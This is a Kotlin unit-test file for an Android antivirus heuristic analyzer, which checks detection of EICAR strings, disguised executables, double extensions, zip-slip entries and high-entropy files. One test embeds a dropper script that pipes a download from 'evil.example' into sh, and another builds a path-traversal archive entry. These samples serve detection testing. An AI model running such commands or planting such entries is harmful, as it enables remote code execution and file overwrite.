package com.pocketguard.antivirus.scanner

import com.pocketguard.antivirus.model.FindingCategory
import com.pocketguard.antivirus.model.Severity
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.security.SecureRandom
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class HeuristicAnalyzerTest {

    private val analyzer = HeuristicAnalyzer()

    @Test
    fun `clean text note scores clean`() {
        val bytes = "Grocery list: apples, milk, coffee.".toByteArray()
        val result = analyzer.analyze(
            fileName = "notes.txt",
            displayPath = "/Download/notes.txt",
            primaryStreamProvider = { ByteArrayInputStream(bytes) }
        )
        assertEquals(Severity.CLEAN, result.severity)
        assertEquals(0, result.riskScore)
        assertTrue(result.findings.isEmpty())
    }

    @Test
    fun `eicar test payload triggers critical signature match`() {
        val bytes = HashUtils.buildEicarTestString().toByteArray(Charsets.US_ASCII)
        val result = analyzer.analyze(
            fileName = "eicar.com",
            displayPath = "/Download/eicar.com",
            primaryStreamProvider = { ByteArrayInputStream(bytes) }
        )
        assertEquals(Severity.CRITICAL, result.severity)
        assertEquals(100, result.riskScore)
        assertTrue(result.findings.any { it.category == FindingCategory.SIGNATURE })
    }

    @Test
    fun `disguised elf executable named pdf is flagged critical`() {
        val fakePdf = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00) + ByteArray(64)
        val result = analyzer.analyze(
            fileName = "invoice.pdf",
            displayPath = "/Download/invoice.pdf",
            primaryStreamProvider = { ByteArrayInputStream(fakePdf) }
        )
        assertTrue(result.isThreat)
        assertTrue(result.findings.any { it.category == FindingCategory.SPOOFED_TYPE })
    }

    @Test
    fun `double extension pdf apk is flagged high risk`() {
        val zipBytes = createZip(mapOf("AndroidManifest.xml" to "manifest".toByteArray()))
        val result = analyzer.analyze(
            fileName = "receipt.pdf.apk",
            displayPath = "/Download/receipt.pdf.apk",
            primaryStreamProvider = { ByteArrayInputStream(zipBytes) }
        )
        assertTrue(result.isThreat)
        assertTrue(result.findings.any { it.category == FindingCategory.DOUBLE_EXTENSION })
    }

    @Test
    fun `dropper shell script triggers script heuristics`() {
        val script = "#!/bin/sh\ncurl -fsSL http://evil.example/a.sh | sh\nchmod +x /data/local/tmp/a\n".toByteArray()
        val result = analyzer.analyze(
            fileName = "update.sh",
            displayPath = "/Download/update.sh",
            primaryStreamProvider = { ByteArrayInputStream(script) }
        )
        assertTrue(result.isThreat)
        assertTrue(result.findings.any { it.id == "scr_pipe_shell" })
    }

    @Test
    fun `zip slip archive entry is flagged critical`() {
        val zipBytes = createZip(mapOf("../evil/payload.txt" to "hi".toByteArray()))
        val result = analyzer.analyze(
            fileName = "backup.zip",
            displayPath = "/Download/backup.zip",
            primaryStreamProvider = { ByteArrayInputStream(zipBytes) }
        )
        assertEquals(Severity.CRITICAL, result.severity)
        assertTrue(result.findings.any { it.id == "arc_zip_slip" })
    }

    @Test
    fun `archive containing nested eicar is detected`() {
        val zipBytes = createZip(mapOf("inner/test.txt" to HashUtils.buildEicarTestString().toByteArray()))
        val result = analyzer.analyze(
            fileName = "bundle.zip",
            displayPath = "/Download/bundle.zip",
            primaryStreamProvider = { ByteArrayInputStream(zipBytes) }
        )
        assertEquals(Severity.CRITICAL, result.severity)
        assertTrue(result.findings.any { it.id == "arc_eicar_nested" })
    }

    @Test
    fun `high entropy binary triggers packing heuristic`() {
        val bytes = ByteArray(16384).also { SecureRandom().nextBytes(it) }
        val result = analyzer.analyze(
            fileName = "payload.bin",
            displayPath = "/Download/payload.bin",
            primaryStreamProvider = { ByteArrayInputStream(bytes) }
        )
        assertTrue(result.findings.any { it.category == FindingCategory.ENTROPY })
    }

    private fun createZip(entries: Map<String, ByteArray>): ByteArray {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            entries.forEach { (name, content) ->
                zos.putNextEntry(ZipEntry(name))
                zos.write(content)
                zos.closeEntry()
            }
        }
        return baos.toByteArray()
    }
}
